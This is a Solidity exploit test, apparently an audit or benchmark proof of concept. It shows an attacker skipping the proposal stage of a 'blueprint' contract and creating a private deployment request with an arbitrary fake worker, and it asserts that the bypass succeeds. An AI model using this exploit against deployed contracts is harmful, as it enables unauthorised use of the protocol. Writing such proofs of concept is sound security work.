// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_128_L11_r3 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address user = makeAddr("user");
        address attacker = makeAddr("attacker");
        _attacker(attacker);

        // Normal setup: user creates a project with a proposal request (pending solver approval)
        bytes32 userPid = bytes32(0x2723a34e38d0f0aa09ce626f00aa23c0464b52c75516cf3203cc4c9afeaf2980);
        vm.prank(user);
        blueprint.createProjectIDAndProposalRequest(userPid, "recParam", "https://server");
        assertTrue(blueprint.getLatestProposalRequestID(user) != 0, "user proposal should exist");

        // Attacker bypasses the proposal stage entirely: creates a project and immediately
        // requests a private deployment with an arbitrary worker, with no proposal request at all.
        bytes32 atkPid = bytes32(0x1111111111111111111111111111111111111111111111111111111111111111);
        address fakeWorker = makeAddr("fakeWorker");
        bytes memory data = abi.encodeWithSelector(
            blueprint.createProjectIDAndPrivateDeploymentRequest.selector,
            atkPid,
            "attackerProposal",
            fakeWorker,
            "https://attacker"
        );
        vm.prank(attacker);
        bool ok = _bypass("deploymentWithoutProposal", address(blueprint), data);
        assertTrue(ok, "bypass failed: deployment without proposal was blocked");

        // Harmful outcome: attacker has an active deployment request but never made a proposal
        assertTrue(
            blueprint.getLatestDeploymentRequestID(attacker) != 0,
            "deployment request should be recorded for attacker"
        );
        assertEq(
            blueprint.getLatestProposalRequestID(attacker),
            bytes32(0),
            "attacker never created a proposal request"
        );
    }
}
